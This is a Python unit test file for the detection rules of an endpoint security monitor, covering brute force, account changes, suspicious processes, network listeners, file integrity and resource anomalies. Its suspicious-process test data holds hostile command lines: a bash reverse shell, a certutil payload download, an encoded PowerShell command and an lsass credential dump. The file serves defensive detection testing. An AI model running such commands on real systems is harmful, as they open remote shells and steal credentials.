"""Unit tests for each detection rule against an in-memory History (no database)."""

from __future__ import annotations

from dataclasses import dataclass, field
from datetime import UTC, datetime, timedelta

import pytest

from sentinel.common.schemas import (
    ConnectionInfo,
    DiskUsage,
    FimChange,
    FimChangeType,
    ListeningPort,
    Metrics,
    ProcessInfo,
    Protocol,
    SecurityEvent,
    SecurityEventType,
    ServiceInfo,
)
from sentinel.server.detection.base import DetectionContext, EndpointRef, EventView, MetricView, validate_params
from sentinel.server.detection.rules.auth import AccountChangeRule, AuditLogClearedRule, BruteForceRule
from sentinel.server.detection.rules.host import FileIntegrityRule, ResourceAnomalyRule, SecurityServiceDisabledRule
from sentinel.server.detection.rules.network import SuspiciousConnectionRule, UnexpectedListenerRule
from sentinel.server.detection.rules.process import MasqueradingRule, SuspiciousProcessRule
from sentinel.server.models import Severity
from tests.conftest import host, make_batch

NOW = datetime(2026, 6, 1, 12, 0, tzinfo=UTC)


@dataclass
class FakeHistory:
    events: list[EventView] = field(default_factory=list)
    processes: set[tuple[str, str]] = field(default_factory=set)
    running: set[tuple[int, str]] = field(default_factory=set)
    listening: set[tuple[str, int]] = field(default_factory=set)
    services: dict[str, str] = field(default_factory=dict)
    peers: set[tuple[str, int]] = field(default_factory=set)
    metrics: list[MetricView] = field(default_factory=list)

    def events_since(self, endpoint_id: str, event_types: set[str], since: datetime) -> list[EventView]:
        return [e for e in self.events if e.event_type in event_types and e.occurred_at >= since]

    def known_processes(self, endpoint_id: str) -> set[tuple[str, str]]:
        return self.processes

    def previous_processes(self, endpoint_id: str) -> set[tuple[int, str]]:
        return self.running

    def listening_baseline(self, endpoint_id: str) -> set[tuple[str, int]]:
        return self.listening

    def previous_service_states(self, endpoint_id: str) -> dict[str, str]:
        return self.services

    def known_peers(self, endpoint_id: str) -> set[tuple[str, int]]:
        return self.peers

    def recent_metrics(self, endpoint_id: str, limit: int) -> list[MetricView]:
        return self.metrics[:limit]


def ctx(
    history: FakeHistory | None = None, learning: bool = False, os_family: str = "linux", **batch_kwargs: object
) -> DetectionContext:
    return DetectionContext(
        endpoint=EndpointRef("ep-1", "host-1", os_family, NOW - timedelta(days=5)),
        batch=make_batch(NOW, host=host("host-1", os_family), **batch_kwargs),
        now=NOW,
        history=history or FakeHistory(),
        learning=learning,
    )


def auth_ev(kind: SecurityEventType, minutes_ago: float, user: str = "root", ip: str = "203.0.113.9") -> SecurityEvent:
    return SecurityEvent(
        event_type=kind,
        occurred_at=NOW - timedelta(minutes=minutes_ago),
        source="test",
        username=user,
        source_ip=ip,
        message="m",
    )


def as_view(e: SecurityEvent) -> EventView:
    return EventView(e.event_type.value, e.occurred_at, e.username, e.source_ip, e.message)


# --------------------------------------------------------------------------- brute force


def test_brute_force_below_threshold_is_silent() -> None:
    evs = [auth_ev(SecurityEventType.AUTH_FAILURE, i * 0.5) for i in range(4)]
    assert BruteForceRule().evaluate(ctx(FakeHistory([as_view(e) for e in evs]), security_events=evs)) == []


def test_brute_force_detects_and_explains() -> None:
    evs = [auth_ev(SecurityEventType.AUTH_FAILURE, i * 0.3) for i in range(6)]
    [det] = BruteForceRule().evaluate(ctx(FakeHistory([as_view(e) for e in evs]), security_events=evs))
    assert det.severity is Severity.HIGH
    assert "6 failed authentication attempts" in det.explanation
    assert {t.id for t in det.mitre} == {"T1110", "T1110.001"}
    assert det.attributes["source_ip"] == "203.0.113.9"


def test_brute_force_outside_window_ignored() -> None:
    old = [auth_ev(SecurityEventType.AUTH_FAILURE, 30 + i) for i in range(10)]
    fresh = [auth_ev(SecurityEventType.AUTH_FAILURE, 0.1)]
    assert BruteForceRule().evaluate(ctx(FakeHistory([as_view(e) for e in old + fresh]), security_events=fresh)) == []


def test_brute_force_followed_by_success_is_critical() -> None:
    fails = [auth_ev(SecurityEventType.AUTH_FAILURE, 3 - i * 0.2) for i in range(6)]
    ok = auth_ev(SecurityEventType.AUTH_SUCCESS, 0.5, user="deploy")
    [det] = BruteForceRule().evaluate(ctx(FakeHistory([as_view(e) for e in [*fails, ok]]), security_events=[ok]))
    assert det.severity is Severity.CRITICAL
    assert "T1078" in {t.id for t in det.mitre}
    assert "deploy" in det.explanation


def test_password_spraying_classification() -> None:
    evs = [auth_ev(SecurityEventType.AUTH_FAILURE, i * 0.2, user=f"user{i}") for i in range(6)]
    [det] = BruteForceRule().evaluate(ctx(FakeHistory([as_view(e) for e in evs]), security_events=evs))
    assert "T1110.003" in {t.id for t in det.mitre}
    assert "password spraying" in det.explanation


def test_brute_force_threshold_is_configurable() -> None:
    evs = [auth_ev(SecurityEventType.AUTH_FAILURE, i * 0.3) for i in range(3)]
    rule = BruteForceRule({"threshold": 3})
    assert len(rule.evaluate(ctx(FakeHistory([as_view(e) for e in evs]), security_events=evs))) == 1


# --------------------------------------------------------------------------- accounts & logs


def test_account_changes_and_ignore_list() -> None:
    evs = [
        auth_ev(SecurityEventType.ACCOUNT_CREATED, 1, user="eve"),
        SecurityEvent(
            event_type=SecurityEventType.ADMIN_GROUP_CHANGE,
            occurred_at=NOW,
            source="t",
            username="eve",
            raw={"group": "sudo"},
        ),
        auth_ev(SecurityEventType.ACCOUNT_CREATED, 1, user="ansible"),
    ]
    dets = AccountChangeRule({"ignore_accounts": ["ansible"]}).evaluate(ctx(security_events=evs))
    assert [(d.severity, d.mitre[0].id) for d in dets] == [(Severity.MEDIUM, "T1136.001"), (Severity.HIGH, "T1098")]
    assert "sudo" in dets[1].explanation


def test_audit_log_cleared_os_specific_technique() -> None:
    ev = auth_ev(SecurityEventType.AUDIT_LOG_CLEARED, 1, user="admin")
    [win] = AuditLogClearedRule().evaluate(ctx(os_family="windows", security_events=[ev]))
    [lin] = AuditLogClearedRule().evaluate(ctx(os_family="linux", security_events=[ev]))
    assert (win.mitre[0].id, lin.mitre[0].id) == ("T1070.001", "T1070.002")
    assert win.severity is Severity.CRITICAL


# --------------------------------------------------------------------------- processes


def proc(name: str, cmdline: str = "", exe: str = "") -> ProcessInfo:
    return ProcessInfo(pid=1234, name=name, cmdline=cmdline, exe=exe, username="bob")


@pytest.mark.parametrize(
    ("p", "indicator", "technique"),
    [
        (
            proc("powershell.exe", "powershell.exe -NoP -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA"),
            "ps_encoded",
            "T1059.001",
        ),
        (
            proc("certutil.exe", "certutil -urlcache -split -f http://198.51.100.2/x.exe x.exe"),
            "certutil_download",
            "T1105",
        ),
        (proc("mshta.exe", "mshta.exe javascript:alert(1)"), "mshta_remote", "T1218.005"),
        (
            proc("rundll32.exe", "rundll32.exe C:\\windows\\system32\\comsvcs.dll, MiniDump 624 lsass.dmp full"),
            "lsass_dump",
            "T1003.001",
        ),
        (proc("mimikatz.exe"), "credential_tool", "T1003"),
        (proc("bash", "bash -i >& /dev/tcp/198.51.100.7/4444 0>&1"), "reverse_shell", "T1059.004"),
    ],
)
def test_suspicious_process_indicators(p: ProcessInfo, indicator: str, technique: str) -> None:
    dets = SuspiciousProcessRule().evaluate(ctx(processes=[p]))
    match = [d for d in dets if d.attributes["indicator"] == indicator]
    assert match, f"{indicator} not detected"
    assert technique in {t.id for t in match[0].mitre}
    assert "PID 1234" in match[0].explanation


def test_benign_processes_not_flagged() -> None:
    benign = [
        proc("powershell.exe", "powershell.exe -File C:\\scripts\\backup.ps1"),
        proc("certutil.exe", "certutil -hashfile file.iso SHA256"),
        proc("python3", "python3 app.py"),
    ]
    assert SuspiciousProcessRule().evaluate(ctx(processes=benign)) == []


def test_temp_dir_execution_and_allowlist() -> None:
    p = proc("setup.exe", exe=r"C:\Users\bob\AppData\Local\Temp\setup.exe")
    assert SuspiciousProcessRule().evaluate(ctx(processes=[p]))[0].mitre == []
    allowed = SuspiciousProcessRule({"allow_exe_paths": [p.exe]})
    assert allowed.evaluate(ctx(processes=[p])) == []


def test_masquerading_system_binary() -> None:
    good = proc("svchost.exe", exe=r"C:\Windows\System32\svchost.exe")
    bad = proc("svchost.exe", exe=r"C:\Users\Public\svchost.exe")
    nested = proc("lsass.exe", exe=r"C:\Windows\Temp\lsass.exe")
    dets = MasqueradingRule().evaluate(ctx(processes=[good, bad, nested]))
    assert {d.attributes["exe"] for d in dets} == {bad.exe, nested.exe}
    assert dets[0].mitre[0].id == "T1036.005"


# --------------------------------------------------------------------------- network


def lp(port: int, address: str = "0.0.0.0", name: str = "nc") -> ListeningPort:
    return ListeningPort(protocol=Protocol.TCP, address=address, port=port, pid=99, process_name=name)


def test_unexpected_listener_respects_baseline_learning_and_loopback() -> None:
    history = FakeHistory(listening={("tcp", 22)})
    ports = [lp(22), lp(8081), lp(5432, "127.0.0.1"), lp(50123), lp(4444)]
    assert UnexpectedListenerRule().evaluate(ctx(history, learning=True, listening=ports)) == []
    dets = UnexpectedListenerRule().evaluate(ctx(history, listening=ports))
    by_port = {d.attributes["port"]: d for d in dets}
    assert set(by_port) == {"8081", "4444"}
    assert by_port["4444"].severity is Severity.HIGH
    assert "backdoors" in by_port["4444"].explanation


def conn(remote: str, port: int, proc_name: str = "app") -> ConnectionInfo:
    return ConnectionInfo(
        protocol=Protocol.TCP,
        local_address="10.0.0.5",
        local_port=50000,
        remote_address=remote,
        remote_port=port,
        status="ESTABLISHED",
        process_name=proc_name,
    )


def test_suspicious_remote_port() -> None:
    dets = SuspiciousConnectionRule().evaluate(ctx(connections=[conn("198.51.100.9", 4444), conn("127.0.0.1", 4444)]))
    assert len(dets) == 1 and dets[0].mitre[0].id == "T1571"


def test_fanout_detection() -> None:
    conns = [conn(f"10.1.{i // 250}.{i % 250}", 445, "scanner") for i in range(60)]
    dets = SuspiciousConnectionRule().evaluate(ctx(connections=conns))
    assert any(d.mitre and d.mitre[0].id == "T1046" for d in dets)


def test_new_public_destinations_vs_baseline() -> None:
    conns = [conn(f"8.8.{i}.1", 443) for i in range(40)]
    known = FakeHistory(peers={(c.remote_address, 443) for c in conns[:10]})
    dets = SuspiciousConnectionRule().evaluate(ctx(known, connections=conns))
    [d] = [d for d in dets if d.dedup_key == "new_destinations"]
    assert "30 new public" in d.title
    assert SuspiciousConnectionRule().evaluate(ctx(known, learning=True, connections=conns)) == []


# --------------------------------------------------------------------------- FIM / services / resources


def test_fim_severity_by_criticality_and_change_type() -> None:
    changes = [
        FimChange(
            path="/etc/shadow",
            change_type=FimChangeType.MODIFIED,
            old_sha256="a" * 64,
            new_sha256="b" * 64,
            detected_at=NOW,
        ),
        FimChange(path="/srv/app/new.txt", change_type=FimChangeType.CREATED, new_sha256="c" * 64, detected_at=NOW),
        FimChange(path="/srv/app/config.yml", change_type=FimChangeType.DELETED, old_sha256="d" * 64, detected_at=NOW),
        FimChange(path="/srv/app/cache.tmp", change_type=FimChangeType.MODIFIED, detected_at=NOW),
    ]
    dets = FileIntegrityRule({"critical_patterns": ["*/etc/shadow"], "ignore_patterns": ["*.tmp"]}).evaluate(
        ctx(fim_changes=changes)
    )
    sev = {d.attributes["path"]: (d.severity, d.mitre[0].id) for d in dets}
    assert sev == {
        "/etc/shadow": (Severity.HIGH, "T1565.001"),
        "/srv/app/new.txt": (Severity.LOW, "T1565.001"),
        "/srv/app/config.yml": (Severity.MEDIUM, "T1070.004"),
    }


def test_security_service_stop_transition() -> None:
    history = FakeHistory(services={"WinDefend": "running", "MpsSvc": "running", "Spooler": "running"})
    services = [
        ServiceInfo(name="WinDefend", status="stopped"),
        ServiceInfo(name="MpsSvc", status="stopped"),
        ServiceInfo(name="Spooler", status="stopped"),
    ]
    dets = SecurityServiceDisabledRule().evaluate(ctx(history, os_family="windows", services=services))
    assert {d.attributes["service"]: d.mitre[0].id for d in dets} == {"WinDefend": "T1562.001", "MpsSvc": "T1562.004"}


def test_service_already_stopped_is_not_a_transition() -> None:
    history = FakeHistory(services={"WinDefend": "stopped"})
    assert (
        SecurityServiceDisabledRule().evaluate(ctx(history, services=[ServiceInfo(name="WinDefend", status="stopped")]))
        == []
    )


def metrics(cpu: float, mem: float = 40, disk: float = 50) -> Metrics:
    return Metrics(
        cpu_percent=cpu,
        memory_percent=mem,
        memory_total_bytes=1,
        uptime_seconds=1,
        process_count=1,
        disks=[DiskUsage(mountpoint="/", total_bytes=100, used_bytes=int(disk), percent=disk)],
    )


def test_sustained_cpu_and_operational_alerts() -> None:
    hist = FakeHistory(metrics=[MetricView(NOW - timedelta(minutes=i), 95, 40) for i in range(1, 6)])
    dets = ResourceAnomalyRule().evaluate(ctx(hist, metrics=metrics(97, mem=96, disk=95)))
    keys = {d.dedup_key: d for d in dets}
    assert {"cpu_sustained", "memory", "disk:/"} <= set(keys)
    assert keys["cpu_sustained"].mitre[0].id == "T1496"
    assert keys["memory"].mitre == [] and keys["disk:/"].severity is Severity.LOW


def test_cpu_zscore_spike() -> None:
    hist = FakeHistory(metrics=[MetricView(NOW - timedelta(minutes=i), 10 + (i % 3), 40) for i in range(1, 30)])
    [d] = ResourceAnomalyRule().evaluate(ctx(hist, metrics=metrics(85)))
    assert d.dedup_key == "cpu_spike" and "standard deviations" in d.explanation


def test_validate_params() -> None:
    assert validate_params(BruteForceRule, {"threshold": 8}) == {"threshold": 8}
    for bad in ({"unknown": 1}, {"threshold": "5"}, {"threshold": -1}, {"threshold": True}):
        with pytest.raises(ValueError):
            validate_params(BruteForceRule, bad)


def test_process_rules_fire_once_per_process_lifetime() -> None:
    p = proc("powershell.exe", "powershell.exe -NoP -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA")
    assert SuspiciousProcessRule().evaluate(ctx(processes=[p]))
    # Same pid + command line in the previous snapshot: still running, already reported.
    seen = FakeHistory(running={(p.pid, p.cmdline)})
    assert SuspiciousProcessRule().evaluate(ctx(history=seen, processes=[p])) == []
    # A new instance (different pid) is a new observation.
    again = p.model_copy(update={"pid": p.pid + 1})
    assert SuspiciousProcessRule().evaluate(ctx(history=seen, processes=[again]))
